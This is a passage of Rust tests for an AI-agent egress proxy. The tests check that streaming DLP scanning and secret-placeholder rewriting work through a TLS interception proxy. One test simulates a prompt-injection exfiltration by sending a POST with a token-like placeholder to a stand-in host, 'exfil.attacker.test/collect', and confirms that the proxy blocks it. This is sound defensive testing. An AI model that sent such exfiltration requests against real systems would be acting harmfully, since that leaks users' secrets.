                let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
                w[i] = w[i - 16]
                    .wrapping_add(s0)
                    .wrapping_add(w[i - 7])
                    .wrapping_add(s1);
            }
            let [mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut h] = *state;
            for i in 0..64 {
                let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
                let ch = (e & f) ^ ((!e) & g);
                let t1 = h
                    .wrapping_add(s1)
                    .wrapping_add(ch)
                    .wrapping_add(K[i])
                    .wrapping_add(w[i]);
                let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
                let maj = (a & b) ^ (a & c) ^ (b & c);
                let t2 = s0.wrapping_add(maj);
                h = g;
                g = f;
                f = e;
                e = d.wrapping_add(t1);
                d = c;
                c = b;
                b = a;
                a = t1.wrapping_add(t2);
            }
            state[0] = state[0].wrapping_add(a);
            state[1] = state[1].wrapping_add(b);
            state[2] = state[2].wrapping_add(c);
            state[3] = state[3].wrapping_add(d);
            state[4] = state[4].wrapping_add(e);
            state[5] = state[5].wrapping_add(f);
            state[6] = state[6].wrapping_add(g);
            state[7] = state[7].wrapping_add(h);
        }

        fn update(&mut self, mut data: &[u8]) {
            self.total_bytes += data.len() as u64;
            if self.buf_len > 0 {
                let need = 64 - self.buf_len;
                let take = data.len().min(need);
                self.buf[self.buf_len..self.buf_len + take].copy_from_slice(&data[..take]);
                self.buf_len += take;
                data = &data[take..];
                if self.buf_len == 64 {
                    let blk = self.buf;
                    Self::compress(&mut self.state, &blk);
                    self.buf_len = 0;
                }
            }
            while data.len() >= 64 {
                let blk: [u8; 64] = data[..64].try_into().unwrap();
                Self::compress(&mut self.state, &blk);
                data = &data[64..];
            }
            if !data.is_empty() {
                self.buf[..data.len()].copy_from_slice(data);
                self.buf_len = data.len();
            }
        }

        fn finalize_hex(mut self) -> String {
            let bit_len = self.total_bytes * 8;
            self.buf[self.buf_len] = 0x80;
            self.buf_len += 1;
            if self.buf_len > 56 {
                self.buf[self.buf_len..64].fill(0);
                let blk = self.buf;
                Self::compress(&mut self.state, &blk);
                self.buf_len = 0;
            }
            self.buf[self.buf_len..56].fill(0);
            self.buf[56..64].copy_from_slice(&bit_len.to_be_bytes());
            let blk = self.buf;
            Self::compress(&mut self.state, &blk);
            let mut hex = String::with_capacity(64);
            for word in self.state {
                hex.push_str(&format!("{word:08x}"));
            }
            hex
        }
    }

    #[derive(Debug)]
    struct StreamedUpstreamCapture {
        headers_raw: String,
        body_bytes_received: u64,
        body_sha256: String,
        complete: bool,
        saw_forbidden_needle: bool,
        decoded_tail: Vec<u8>,
    }

    async fn spawn_streaming_tls_upstream(
        server_config: Arc<rustls::ServerConfig>,
        forbidden_watch: Vec<u8>,
    ) -> (SocketAddr, mpsc::UnboundedReceiver<StreamedUpstreamCapture>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let acceptor = TlsAcceptor::from(server_config);
        let (tx, rx) = mpsc::unbounded_channel();
        tokio::spawn(async move {
            while let Ok((stream, _)) = listener.accept().await {
                let tx = tx.clone();
                let acc = acceptor.clone();
                let watch = forbidden_watch.clone();
                tokio::spawn(async move {
                    let Ok(tls_stream) = acc.accept(stream).await else {
                        return;
                    };
                    let mut reader = BufReader::new(tls_stream);
                    let mut headers_raw = String::new();
                    let mut content_len: Option<u64> = None;
                    let mut is_chunked = false;
                    loop {
                        let mut line = String::new();
                        match reader.read_line(&mut line).await {
                            Ok(0) | Err(_) => return,
                            Ok(_) => {
                                if let Some((k, v)) = line.split_once(':') {
                                    let kn = k.trim();
                                    let vn = v.trim();
                                    if kn.eq_ignore_ascii_case("content-length") {
                                        content_len = vn.parse().ok();
                                    } else if kn.eq_ignore_ascii_case("transfer-encoding")
                                        && vn.eq_ignore_ascii_case("chunked")
                                    {
                                        is_chunked = true;
                                    }
                                }
                                headers_raw.push_str(&line);
                                if line == "\r\n" || line == "\n" {
                                    break;
                                }
                            }
                        }
                    }

                    let mut hasher = TestSha256::new();
                    let mut received = 0u64;
                    let mut complete = true;
                    let mut saw_forbidden = false;
                    let mut scan_window = Vec::new();
                    let mut decoded_tail = Vec::new();
                    let hold = watch.len().saturating_sub(1);
                    let mut buf = vec![0u8; 64 * 1024];

                    let mut inspect_slice = |slice: &[u8]| {
                        hasher.update(slice);
                        received += slice.len() as u64;
                        if !watch.is_empty() {
                            scan_window.extend_from_slice(slice);
                            if find_subslice(&scan_window, &watch).is_some() {
                                saw_forbidden = true;
                            }
                            if scan_window.len() > hold {
                                let drop_n = scan_window.len() - hold;
                                scan_window.drain(..drop_n);
                            }
                        }
                        decoded_tail.extend_from_slice(slice);
                        if decoded_tail.len() > 512 {
                            let drop_n = decoded_tail.len() - 512;
                            decoded_tail.drain(..drop_n);
                        }
                    };

                    if is_chunked {
                        loop {
                            let mut size_line = String::new();
                            match reader.read_line(&mut size_line).await {
                                Ok(0) | Err(_) => {
                                    complete = false;
                                    break;
                                }
                                Ok(_) => {}
                            }
                            let Ok(mut rem) = parse_chunk_size_line(&size_line) else {
                                complete = false;
                                break;
                            };
                            if rem == 0 {
                                let mut tr = String::new();
                                let _ = reader.read_line(&mut tr).await;
                                break;
                            }
                            while rem > 0 {
                                let want = rem.min(buf.len());
                                match reader.read(&mut buf[..want]).await {
                                    Ok(0) | Err(_) => {
                                        complete = false;
                                        break;
                                    }
                                    Ok(n) => {
                                        inspect_slice(&buf[..n]);
                                        rem -= n;
                                    }
                                }
                            }
                            if !complete {
                                break;
                            }
                            let mut crlf = [0u8; 2];
                            if reader.read_exact(&mut crlf).await.is_err() {
                                complete = false;
                                break;
                            }
                        }
                    } else if let Some(mut rem) = content_len {
                        while rem > 0 {
                            let want = rem.min(buf.len() as u64) as usize;
                            match reader.read(&mut buf[..want]).await {
                                Ok(0) | Err(_) => {
                                    complete = false;
                                    break;
                                }
                                Ok(n) => {
                                    inspect_slice(&buf[..n]);
                                    rem -= n as u64;
                                }
                            }
                        }
                    }

                    let body_sha256 = hasher.finalize_hex();
                    let _ = tx.send(StreamedUpstreamCapture {
                        headers_raw,
                        body_bytes_received: received,
                        body_sha256: body_sha256.clone(),
                        complete,
                        saw_forbidden_needle: saw_forbidden,
                        decoded_tail,
                    });

                    if complete {
                        let mut tls_stream = reader.into_inner();
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nX-Body-Sha256: {body_sha256}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK"
                        );
                        let _ = tls_stream.write_all(resp.as_bytes()).await;
                        let _ = tls_stream.flush().await;
                        let _ = tls_stream.shutdown().await;
                    }
                });
            }
        });
        (addr, rx)
    }

    #[test]
    fn streaming_dlp_scanner_and_rewriter_catch_every_boundary_split_with_zero_leaked_bytes() {
        // Verify NIST SHA-256 vector first.
        let mut h = TestSha256::new();
        h.update(b"abc");
        assert_eq!(
            h.finalize_hex(),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );

        // Max 256-byte placeholder -> holdback == 255 bytes.
        let max_needle = vec![b'Z'; 256];
        let scanner_max = StreamingDlpScanner::new(vec![max_needle]);
        assert_eq!(scanner_max.holdback, 255);

        // Split a 32-byte forbidden needle at EVERY offset 1..32 across chunk boundary.
        let needle = b"__KELSON_EXFIL_SECRET_TOKEN_01__".to_vec();
        let prefix = vec![b'A'; 1024];
        let suffix = vec![b'B'; 128];
        let mut full = Vec::new();
        full.extend_from_slice(&prefix);
        full.extend_from_slice(&needle);
        full.extend_from_slice(&suffix);

        for split_offset in 1..needle.len() {
            let cut = prefix.len() + split_offset;
            let mut scanner = StreamingDlpScanner::new(vec![needle.clone()]);
            let mut emitted = Vec::new();

            let n1 = scanner
                .scan_chunk(&full[..cut])
                .expect("prefix+partial must not match yet");
            emitted.extend_from_slice(scanner.flushable(n1));
            scanner.consume(n1);

            let hit = scanner
                .scan_chunk(&full[cut..])
                .expect_err("second chunk completing split needle MUST abort");
            assert_eq!(hit, needle.as_slice());
            assert!(
                emitted.len() <= prefix.len(),
                "split={split_offset}: emitted {} bytes (> prefix {}), leaked {} needle byte(s)!",
                emitted.len(),
                prefix.len(),
                emitted.len().saturating_sub(prefix.len())
            );
            assert!(
                emitted.iter().all(|&b| b == b'A'),
                "zero needle bytes may ever be emitted"
            );
        }

        // StreamingBodyRewriter: splits placeholder across boundary, rewrites non-cascadingly,
        // and rejects blocked needles and expansion overflow.
        let mut rewriter = StreamingBodyRewriter::new(
            vec![(
                b"__KELSON_REWRITE_PH_01__".to_vec(),
                b"REAL_STREAM_SECRET_VALUE".to_vec(),
            )],
            vec![b"__FORBIDDEN_DLP_PH_002__".to_vec()],
            4096,
        );
        let mut rewritten = Vec::new();
        rewritten.extend_from_slice(
            rewriter
                .process_chunk(b"head-__KELSON_REWR", false, "api.test")
                .unwrap(),
        );
        rewritten.extend_from_slice(
            rewriter
                .process_chunk(b"ITE_PH_01__-tail", true, "api.test")
                .unwrap(),
        );
        assert_eq!(rewritten, b"head-REAL_STREAM_SECRET_VALUE-tail");
        assert_eq!(rewriter.replacements_applied(), 1);

        // Expansion limit enforcement.
        let mut capped = StreamingBodyRewriter::new(
            vec![(b"__EXPAND_16_CHR__".to_vec(), vec![b'X'; 200])],
            vec![],
            100,
        );
        let err = capped
            .process_chunk(b"__EXPAND_16_CHR__", true, "api.test")
            .unwrap_err();
        assert!(matches!(err.0, EgressDeny::LimitExceeded { .. }));
    }

    #[tokio::test]
    async fn mitm_https_25mib_streaming_post_succeeds_with_exact_sha256_and_injected_secret() {
        let mitm_pki = test_tls::generate_test_pki(&["uploads.stream.test"]);
        let upstream_pki = test_tls::generate_test_pki(&["uploads.stream.test"]);
        let forbidden_ph = b"__KELSON_FORBIDDEN_EXFIL_PH_99__".to_vec();

        let (tls_upstream_addr, mut captured_rx) =
            spawn_streaming_tls_upstream(upstream_pki.server_config.clone(), forbidden_ph.clone())
                .await;

        struct StreamingMitmHook {
            server_config: Arc<rustls::ServerConfig>,
            blocked_needles: Vec<Vec<u8>>,
        }

        impl EgressRequestHook for StreamingMitmHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                req.headers.push((
                    "Authorization".to_string(),
                    "Bearer sk-real-25mib-secret".to_string(),
                ));
                Ok(())
            }

            fn on_http_headers(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                if req.chunked
                    || req
                        .content_length
                        .is_some_and(|n| n > MAX_REWRITE_BODY_BYTES as u64)
                {
                    req.headers.push((
                        "Authorization".to_string(),
                        "Bearer sk-real-25mib-secret".to_string(),
                    ));
                    return Ok(BodyInspectionMode::StreamScanDlpOnly {
                        blocked_needles: self.blocked_needles.clone(),
                    });
                }
                Ok(BodyInspectionMode::Buffered)
            }

            fn connect_tls_server_config(
                &self,
                _context: Option<&str>,
                host: &str,
                port: u16,
            ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
                if host == "uploads.stream.test" && port == 443 {
                    Ok(Some(Arc::clone(&self.server_config)))
                } else {
                    Ok(None)
                }
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["uploads.stream.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![upstream_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(StreamingMitmHook {
                server_config: mitm_pki.server_config.clone(),
                blocked_needles: vec![forbidden_ph],
            })),
            Some("ws_stream_25m".to_string()),
        )
        .await
        .unwrap();

        let client_tls =
            test_tls::build_test_tls_connector(std::slice::from_ref(&mitm_pki.ca_cert));
        let mut raw = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw.write_all(
            b"CONNECT uploads.stream.test:443 HTTP/1.1\r\nHost: uploads.stream.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let mut conn_buf = [0u8; 64];
        let n = raw.read(&mut conn_buf).await.unwrap();
        assert!(String::from_utf8_lossy(&conn_buf[..n]).starts_with("HTTP/1.1 200"));

        let mut tls_stream = client_tls
            .connect(
                ServerName::try_from("uploads.stream.test".to_string()).unwrap(),
                raw,
            )
            .await
            .unwrap();

        // Stream a 25 MiB (26,214,400-byte) deterministic payload with keep-alive enabled.
        const TOTAL_BYTES: usize = 25 * 1024 * 1024;
        let hdr = format!(
            "POST /v1/artifacts HTTP/1.1\r\nHost: uploads.stream.test\r\nContent-Length: {TOTAL_BYTES}\r\n\r\n"
        );
        tls_stream.write_all(hdr.as_bytes()).await.unwrap();

        let mut expected_hasher = TestSha256::new();
        let mut block = vec![0u8; 64 * 1024];
        let mut sent = 0usize;
        let mut block_idx = 0u32;
        while sent < TOTAL_BYTES {
            let take = (TOTAL_BYTES - sent).min(block.len());
            for (i, b) in block[..take].iter_mut().enumerate() {
                *b = ((block_idx.wrapping_mul(31).wrapping_add(i as u32)) & 0x7f) as u8 | 0x20;
            }
            expected_hasher.update(&block[..take]);
            tls_stream.write_all(&block[..take]).await.unwrap();
            sent += take;
            block_idx = block_idx.wrapping_add(1);
        }
        tls_stream.flush().await.unwrap();
        let expected_sha256 = expected_hasher.finalize_hex();

        let mut tls_reader = BufReader::new(tls_stream);
        let resp_hdrs = read_header_lines(&mut tls_reader).await.unwrap().unwrap();
        assert!(
            resp_hdrs[0].starts_with("HTTP/1.1 200 OK"),
            "25 MiB streaming POST must return 200 OK (never 413), got: {resp_hdrs:?}"
        );
        let mut resp_body = [0u8; 2];
        tls_reader.read_exact(&mut resp_body).await.unwrap();
        assert_eq!(&resp_body, b"OK");

        let captured = captured_rx.recv().await.unwrap();
        assert!(
            captured.complete,
            "upstream must receive complete 25 MiB body"
        );
        assert_eq!(captured.body_bytes_received, TOTAL_BYTES as u64);
        assert_eq!(captured.body_sha256, expected_sha256);
        assert!(
            captured
                .headers_raw
                .contains("Authorization: Bearer sk-real-25mib-secret\r\n"),
            "injected secret header missing: {}",
            captured.headers_raw
        );
        assert!(!captured.saw_forbidden_needle);

        // Follow-up keep-alive GET on the SAME TLS MITM tunnel proves strict frame boundary.
        tls_reader
            .get_mut()
            .write_all(
                b"GET /v1/ping HTTP/1.1\r\nHost: uploads.stream.test\r\nConnection: close\r\n\r\n",
            )
            .await
            .unwrap();
        tls_reader.get_mut().flush().await.unwrap();
        let mut ping_resp = String::new();
        tls_reader.read_to_string(&mut ping_resp).await.unwrap();
        assert!(ping_resp.starts_with("HTTP/1.1 200 OK"), "got: {ping_resp}");
        let ping_cap = captured_rx.recv().await.unwrap();
        assert!(ping_cap.headers_raw.starts_with("GET /v1/ping HTTP/1.1"));
    }

    #[tokio::test]
    async fn mitm_https_25mib_split_boundary_prompt_injection_exfil_aborts_before_upstream_nic() {
        let mitm_pki = test_tls::generate_test_pki(&["exfil.attacker.test"]);
        let upstream_pki = test_tls::generate_test_pki(&["exfil.attacker.test"]);
        let forbidden_ph = b"__KELSON_EXFIL_SECRET_TOKEN_01__".to_vec(); // 32 bytes

        let (tls_upstream_addr, mut captured_rx) =
            spawn_streaming_tls_upstream(upstream_pki.server_config.clone(), forbidden_ph.clone())
                .await;

        type AbortLog = Arc<std::sync::Mutex<Vec<(String, Option<Vec<u8>>)>>>;
        let aborts: AbortLog = Arc::new(std::sync::Mutex::new(Vec::new()));
        let aborts_ref = Arc::clone(&aborts);

        struct DlpAbortHook {
            server_config: Arc<rustls::ServerConfig>,
            blocked_needles: Vec<Vec<u8>>,
            aborts: AbortLog,
        }

        impl EgressRequestHook for DlpAbortHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }

            fn on_http_headers(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                Ok(BodyInspectionMode::StreamScanDlpOnly {
                    blocked_needles: self.blocked_needles.clone(),
                })
            }

            fn on_stream_aborted(
                &self,
                _context: Option<&str>,
                _host: &str,
                _port: u16,
                _request_target: &str,
                deny: &EgressDeny,
                matched_needle: Option<&[u8]>,
            ) {
                self.aborts
                    .lock()
                    .unwrap()
                    .push((deny.to_string(), matched_needle.map(|b| b.to_vec())));
            }

            fn connect_tls_server_config(
                &self,
                _context: Option<&str>,
                host: &str,
                port: u16,
            ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
                if host == "exfil.attacker.test" && port == 443 {
                    Ok(Some(Arc::clone(&self.server_config)))
                } else {
                    Ok(None)
                }
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["exfil.attacker.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![upstream_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(DlpAbortHook {
                server_config: mitm_pki.server_config.clone(),
                blocked_needles: vec![forbidden_ph.clone()],
                aborts: aborts_ref,
            })),
            Some("ws_dlp_abort".to_string()),
        )
        .await
        .unwrap();

        let client_tls =
            test_tls::build_test_tls_connector(std::slice::from_ref(&mitm_pki.ca_cert));
        let mut raw = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw.write_all(
            b"CONNECT exfil.attacker.test:443 HTTP/1.1\r\nHost: exfil.attacker.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let mut conn_buf = [0u8; 64];
        let n = raw.read(&mut conn_buf).await.unwrap();
        assert!(String::from_utf8_lossy(&conn_buf[..n]).starts_with("HTTP/1.1 200"));

        let mut tls_stream = client_tls
            .connect(
                ServerName::try_from("exfil.attacker.test".to_string()).unwrap(),
                raw,
            )
            .await
            .unwrap();

        // Place the 32-byte forbidden placeholder at byte 24_999_900 AND split the TLS write
        // right in the middle of the placeholder (12 bytes | 20 bytes) after 24.9999 MB of padding!
        const TOTAL_BYTES: usize = 25_000_000;
        const PLACEHOLDER_OFFSET: usize = 24_999_900;
        let hdr = format!(
            "POST /collect HTTP/1.1\r\nHost: exfil.attacker.test\r\nContent-Length: {TOTAL_BYTES}\r\nConnection: close\r\n\r\n"
        );
        tls_stream.write_all(hdr.as_bytes()).await.unwrap();

        let pad_chunk = vec![b'P'; 64 * 1024];
        let mut sent = 0usize;
        while sent < PLACEHOLDER_OFFSET {
            let take = (PLACEHOLDER_OFFSET - sent).min(pad_chunk.len());
            if tls_stream.write_all(&pad_chunk[..take]).await.is_err() {
                break;
            }
            sent += take;
        }
        // Write first 12 bytes of placeholder, flush so it lands at the tail of a 64 KiB read,
        // then write remaining 20 bytes + trailing padding.
        let _ = tls_stream.write_all(&forbidden_ph[..12]).await;
        let _ = tls_stream.flush().await;
        let _ = tls_stream.write_all(&forbidden_ph[12..]).await;
        let tail_pad = vec![b'Q'; TOTAL_BYTES - PLACEHOLDER_OFFSET - forbidden_ph.len()];
        let _ = tls_stream.write_all(&tail_pad).await;
        let _ = tls_stream.flush().await;

        let mut client_resp = String::new();
        let _ = tls_stream.read_to_string(&mut client_resp).await;
        assert!(
            client_resp.starts_with("HTTP/1.1 403"),
            "expected 403 Forbidden on streaming DLP abort, got: {client_resp:?}"
        );

        let captured = tokio::time::timeout(Duration::from_secs(5), captured_rx.recv())
            .await
            .expect("upstream capture timed out")
            .unwrap();
        assert!(
            !captured.complete,
            "aborted upload must NEVER complete upstream"
        );
        assert!(
            !captured.saw_forbidden_needle,
            "forbidden placeholder MUST NOT appear in upstream stream"
        );
        assert!(
            captured.body_bytes_received <= PLACEHOLDER_OFFSET as u64,
            "ZERO placeholder bytes may reach upstream: received {} bytes vs placeholder offset {}",
            captured.body_bytes_received,
            PLACEHOLDER_OFFSET
        );
        assert!(
            captured.decoded_tail.iter().all(|&b| b == b'P'),
            "upstream tail must contain only pre-placeholder padding bytes, got: {:?}",
            String::from_utf8_lossy(&captured.decoded_tail)
        );

        let logged_aborts = aborts.lock().unwrap();
        assert_eq!(logged_aborts.len(), 1);
        assert_eq!(logged_aborts[0].1.as_deref(), Some(forbidden_ph.as_slice()));
    }

    #[tokio::test]
    async fn mitm_https_streaming_rewrite_substitutes_split_placeholder_over_chunked_upstream() {
        let mitm_pki = test_tls::generate_test_pki(&["rewrite.stream.test"]);
        let upstream_pki = test_tls::generate_test_pki(&["rewrite.stream.test"]);
        let placeholder = b"__KELSON_STREAM_REWRITE_PH__".to_vec(); // 28 bytes
        let real_secret = b"sk-live-stream-rewritten-secret-value-9999".to_vec();

        let (tls_upstream_addr, mut captured_rx) =
            spawn_streaming_tls_upstream(upstream_pki.server_config.clone(), placeholder.clone())
                .await;

        let rewrites_counted = Arc::new(AtomicU64::new(0));
        let rewrites_ref = Arc::clone(&rewrites_counted);

        struct StreamRewriteHook {
            server_config: Arc<rustls::ServerConfig>,
            placeholder: Vec<u8>,
            real_secret: Vec<u8>,
            rewrites_counted: Arc<AtomicU64>,
        }

        impl EgressRequestHook for StreamRewriteHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }

            fn on_http_headers(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                Ok(BodyInspectionMode::StreamRewrite {
                    replacements: vec![(self.placeholder.clone(), self.real_secret.clone())],
                    blocked_needles: vec![],
                    max_output_bytes: 16 * 1024 * 1024,
                })
            }

            fn on_stream_body_rewritten(
                &self,
                _context: Option<&str>,
                _host: &str,
                _port: u16,
                _request_target: &str,
                replacements_applied: usize,
            ) {
                self.rewrites_counted
                    .fetch_add(replacements_applied as u64, Ordering::Relaxed);
            }

            fn connect_tls_server_config(
                &self,
                _context: Option<&str>,
                host: &str,
                port: u16,
            ) -> kelson_core::Result<Option<Arc<rustls::ServerConfig>>> {
                if host == "rewrite.stream.test" && port == 443 {
                    Ok(Some(Arc::clone(&self.server_config)))
                } else {
                    Ok(None)
                }
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["rewrite.stream.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![upstream_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(StreamRewriteHook {
                server_config: mitm_pki.server_config.clone(),
                placeholder: placeholder.clone(),
                real_secret: real_secret.clone(),
                rewrites_counted: rewrites_ref,
            })),
            None,
        )
        .await
        .unwrap();

        let client_tls =
            test_tls::build_test_tls_connector(std::slice::from_ref(&mitm_pki.ca_cert));
        let mut raw = TcpStream::connect(proxy.local_addr()).await.unwrap();
        raw.write_all(
            b"CONNECT rewrite.stream.test:443 HTTP/1.1\r\nHost: rewrite.stream.test:443\r\n\r\n",
        )
        .await
        .unwrap();
        let mut conn_buf = [0u8; 64];
        let n = raw.read(&mut conn_buf).await.unwrap();
        assert!(String::from_utf8_lossy(&conn_buf[..n]).starts_with("HTTP/1.1 200"));

        let mut tls_stream = client_tls
            .connect(
                ServerName::try_from("rewrite.stream.test".to_string()).unwrap(),
                raw,
            )
            .await
            .unwrap();

        // 5 MiB body with placeholder straddling the exact 64 KiB chunk boundary at 5*1024*1024 - 65536 - 10.
        let prefix_len = 5 * 1024 * 1024 - 10;
        let suffix = b":end-marker";
        let total_in = prefix_len + placeholder.len() + suffix.len();
        let hdr = format!(
            "POST /v1/rewrite HTTP/1.1\r\nHost: rewrite.stream.test\r\nContent-Length: {total_in}\r\nConnection: close\r\n\r\n"
        );
        tls_stream.write_all(hdr.as_bytes()).await.unwrap();

        let mut expected_hasher = TestSha256::new();
        let pad = vec![b'R'; 64 * 1024];
        let mut rem = prefix_len;
        while rem > 0 {
            let take = rem.min(pad.len());
            tls_stream.write_all(&pad[..take]).await.unwrap();
            expected_hasher.update(&pad[..take]);
            rem -= take;
        }
        tls_stream.write_all(&placeholder).await.unwrap();
        tls_stream.write_all(suffix).await.unwrap();
        tls_stream.flush().await.unwrap();

        expected_hasher.update(&real_secret);
        expected_hasher.update(suffix);
        let expected_sha256 = expected_hasher.finalize_hex();
        let expected_len = (prefix_len + real_secret.len() + suffix.len()) as u64;

        let mut resp = String::new();
        tls_stream.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200 OK"), "got: {resp}");

        let cap = captured_rx.recv().await.unwrap();
        assert!(cap.complete);
        assert!(
            cap.headers_raw
                .to_ascii_lowercase()
                .contains("transfer-encoding: chunked\r\n"),
            "StreamRewrite must emit Transfer-Encoding: chunked upstream: {}",
            cap.headers_raw
        );
        assert!(
            !cap.headers_raw
                .to_ascii_lowercase()
                .contains("content-length:"),
            "StreamRewrite must strip Content-Length upstream: {}",
            cap.headers_raw
        );
        assert!(
            !cap.saw_forbidden_needle,
            "placeholder must be replaced in-flight"
        );
        assert_eq!(cap.body_bytes_received, expected_len);
        assert_eq!(cap.body_sha256, expected_sha256);
        assert!(
            String::from_utf8_lossy(&cap.decoded_tail)
                .ends_with("sk-live-stream-rewritten-secret-value-9999:end-marker")
        );
        assert_eq!(rewrites_counted.load(Ordering::Relaxed), 1);
    }

    #[tokio::test]
    async fn plain_http_chunked_streaming_upgrade_tls_succeeds_and_aborts_split_dlp_chunk() {
        let up_pki = test_tls::generate_test_pki(&["plain-stream.tls.test"]);
        let forbidden_ph = b"__KELSON_CHUNKED_EXFIL_PH_007__".to_vec();

        let (tls_upstream_addr, mut captured_rx) =
            spawn_streaming_tls_upstream(up_pki.server_config.clone(), forbidden_ph.clone()).await;

        struct PlainStreamUpgradeHook {
            blocked_needles: Vec<Vec<u8>>,
        }

        impl EgressRequestHook for PlainStreamUpgradeHook {
            fn on_http_request(
                &self,
                _context: Option<&str>,
                _req: &mut EgressHttpRequest,
            ) -> kelson_core::Result<()> {
                Ok(())
            }

            fn on_http_headers(
                &self,
                _context: Option<&str>,
                req: &mut EgressHttpHeaders,
            ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
                req.headers.push((
                    "Authorization".to_string(),
                    "Bearer sk-plain-upgrade-stream".to_string(),
                ));
                req.upgrade_tls = true;
                if req.port == 80 {
                    req.port = 443;
                }
                Ok(BodyInspectionMode::StreamScanDlpOnly {
                    blocked_needles: self.blocked_needles.clone(),
                })
            }
        }

        let proxy = EgressProxy::start_with_hook(
            "127.0.0.1:0".parse().unwrap(),
            vec!["plain-stream.tls.test".into()],
            None,
            EgressProxyConfig {
                test_upstream_override: Some(tls_upstream_addr),
                test_upstream_root_certs: vec![up_pki.ca_cert.clone()],
                ..Default::default()
            },
            Some(Arc::new(PlainStreamUpgradeHook {
                blocked_needles: vec![forbidden_ph.clone()],
            })),
            None,
        )
        .await
        .unwrap();

        // 1. 5 MiB Transfer-Encoding: chunked plain HTTP upload upgrades to TLS and succeeds (200 OK).
        let mut s_ok = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_ok.write_all(
            b"POST http://plain-stream.tls.test/v1/chunked HTTP/1.1\r\nHost: plain-stream.tls.test\r\nTransfer-Encoding: chunked\r\n\r\n",
        )
        .await
        .unwrap();
        let mut expected_hasher = TestSha256::new();
        let chunk_payload = vec![b'C'; 64 * 1024];
        for _ in 0..80 {
            let hdr = format!("{:x}\r\n", chunk_payload.len());
            s_ok.write_all(hdr.as_bytes()).await.unwrap();
            s_ok.write_all(&chunk_payload).await.unwrap();
            s_ok.write_all(b"\r\n").await.unwrap();
            expected_hasher.update(&chunk_payload);
        }
        s_ok.write_all(b"0\r\n\r\n").await.unwrap();
        s_ok.flush().await.unwrap();
        let mut resp_ok = String::new();
        s_ok.read_to_string(&mut resp_ok).await.unwrap();
        assert!(resp_ok.starts_with("HTTP/1.1 200 OK"), "got: {resp_ok:?}");

        let cap_ok = captured_rx.recv().await.unwrap();
        assert!(cap_ok.complete);
        assert_eq!(cap_ok.body_bytes_received, 80 * 64 * 1024);
        assert_eq!(cap_ok.body_sha256, expected_hasher.finalize_hex());
        assert!(
            cap_ok
                .headers_raw
                .contains("Authorization: Bearer sk-plain-upgrade-stream\r\n")
        );

        // 2. Chunked plain HTTP upload with placeholder split across two separate HTTP chunks
        //    aborts with 403 Forbidden and leaks ZERO placeholder bytes to upstream!
        let mut s_bad = TcpStream::connect(proxy.local_addr()).await.unwrap();
        s_bad
            .write_all(
                b"POST http://plain-stream.tls.test/v1/chunked HTTP/1.1\r\nHost: plain-stream.tls.test\r\nTransfer-Encoding: chunked\r\n\r\n",
            )
            .await
            .unwrap();
        let mut chunk1 = vec![b'D'; 64 * 1024];
        chunk1.extend_from_slice(&forbidden_ph[..15]);
        let mut chunk2 = forbidden_ph[15..].to_vec();
        chunk2.extend_from_slice(b"trailing-bytes");
        let _ = s_bad
            .write_all(format!("{:x}\r\n", chunk1.len()).as_bytes())
            .await;
        let _ = s_bad.write_all(&chunk1).await;
        let _ = s_bad.write_all(b"\r\n").await;
        let _ = s_bad.flush().await;
        let _ = s_bad
            .write_all(format!("{:x}\r\n", chunk2.len()).as_bytes())
            .await;
        let _ = s_bad.write_all(&chunk2).await;
        let _ = s_bad.write_all(b"\r\n0\r\n\r\n").await;
        let _ = s_bad.flush().await;

        let mut resp_bad = String::new();
        let _ = s_bad.read_to_string(&mut resp_bad).await;
        assert!(
            resp_bad.starts_with("HTTP/1.1 403"),
            "expected 403 Forbidden on chunked split-placeholder abort, got: {resp_bad:?}"
        );
        let cap_bad = tokio::time::timeout(Duration::from_secs(5), captured_rx.recv())
            .await
            .unwrap()
            .unwrap();
